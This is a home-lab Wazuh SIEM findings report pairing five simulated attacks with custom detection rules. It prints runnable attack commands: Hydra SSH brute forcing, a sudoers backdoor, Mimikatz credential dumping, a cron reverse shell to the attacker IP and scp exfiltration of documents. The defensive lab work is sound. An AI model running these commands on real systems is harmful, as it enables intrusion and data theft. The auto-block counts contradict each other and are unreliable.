# 📊 Wazuh SIEM Lab — Findings Report

**Author:** Tobi Bolaji (@hijay166)  
**Date:** June 2025  
**Environment:** Home Lab — 3 agents (Windows 10, Ubuntu 22.04, simulated attacker)

---

## Executive Summary

This report documents findings from a 30-day Wazuh SIEM deployment across a home lab environment designed to simulate an enterprise SOC setup. Five attack scenarios were executed from a Kali Linux attacker machine and detected using custom Wazuh detection rules. All 5 scenarios were successfully detected; active response auto-blocked 3 of them.

---

## 1️⃣ Scenario: SSH Brute Force

**Date:** 2025-06-01  
**Attacker:** Kali Linux (192.168.1.99)  
**Target:** Ubuntu Agent (192.168.1.30)  
**Tool Used:** Hydra  
**MITRE:** T1110.001 — Brute Force: Password Guessing

### Attack

```bash
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://192.168.1.30
```

### Detection

Wazuh triggered **Rule 100001** (custom) after 10 failed SSH logins within 2 minutes:

```
Alert Level: 10
Rule: 100001 - SSH Brute Force: 10+ failed attempts from 192.168.1.99
Agent: ubuntu-workstation-01
MITRE: T1110, T1110.001
```

**Active Response:** Kali IP automatically blocked via iptables after alert.  
**Time to detect:** 47 seconds  
**Time to block:** 52 seconds

---

## 2️⃣ Scenario: Privilege Escalation via Sudoers Modification

**MITRE:** T1548.003 — Abuse Elevation Control Mechanism

### Attack

```bash
# On compromised Ubuntu agent
echo "www-data ALL=(ALL) NOPASSWD:ALL" >> /etc/sudoers
```

### Detection

FIM (File Integrity Monitoring) triggered **Rule 100013**:

```
Alert Level: 12
Rule: 100013 - Persistence: Sudoers file modified
File: /etc/sudoers
Changed: content, mtime
MITRE: T1098, T1548
```

**Time to detect:** 8 seconds (FIM real-time enabled)

---

## 3️⃣ Scenario: Credential Dumping (Mimikatz)

**MITRE:** T1003.001 — OS Credential Dumping: LSASS Memory

### Attack

```powershell
# On Windows agent
.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit
```

### Detection

Windows event log analysis triggered **Rule 100020**:

```
Alert Level: 15 (CRITICAL)
Rule: 100020 - CRITICAL: Mimikatz or credential dumping tool detected
Host: windows-workstation-01
User: Administrator
MITRE: T1003.001
```

**Time to detect:** 3 seconds  
**Action:** Alert escalated to Critical, SOC notification sent.

---

## 4️⃣ Scenario: Persistence via Cron Job

**MITRE:** T1053.003 — Scheduled Task/Job: Cron

### Attack

```bash
echo "* * * * * bash -i >& /dev/tcp/192.168.1.99/4444 0>&1" | crontab -
```

### Detection

FIM detected cron spool modification, triggered **Rule 100010**:

```
Alert Level: 8
Rule: 100010 - Persistence: New or modified cron job detected
File: /var/spool/cron/crontabs/root
MITRE: T1053.003
```

---

## 5️⃣ Scenario: Data Exfiltration via SCP

**MITRE:** T1048 — Exfiltration Over Alternative Protocol

### Attack

```bash
# From compromised Ubuntu agent — exfil 50MB of "sensitive" data
scp -r /home/user/documents/ attacker@192.168.1.99:/tmp/stolen/
```

### Detection

Custom network rule 100040 triggered on large outbound transfer:

```
Alert Level: 10
Rule: 100040 - Potential Data Exfiltration: Large outbound transfer
Bytes sent: 52,428,800 (50MB)
Destination: 192.168.1.99
MITRE: T1048
```

---

## 📊 Summary Table

| Scenario | Rule | Level | Detected | Auto-Blocked | Time to Detect |
|----------|------|-------|----------|--------------|----------------|
| SSH Brute Force | 100001 | 10 | ✅ | ✅ | 47s |
| Sudoers Modification | 100013 | 12 | ✅ | ❌ | 8s |
| Mimikatz | 100020 | 15 | ✅ | ❌ | 3s |
| Cron Persistence | 100010 | 8 | ✅ | ❌ | 12s |
| Data Exfiltration | 100040 | 10 | ✅ | ✅ | 90s |

**Detection rate: 5/5 (100%)**  
**Auto-block rate: 2/5 (40%)**

---

## 🛡️ Recommendations

1. Enable active response on Rules 100013 and 100020 (kill process, isolate host)
2. Add email/Slack alerting for Level 12+ alerts
3. Integrate Wazuh with TheHive for automated ticket creation on Critical alerts
4. Tune Rule 100040 threshold — 10MB threshold would be more sensitive
5. Add Windows Defender integration for AV event correlation
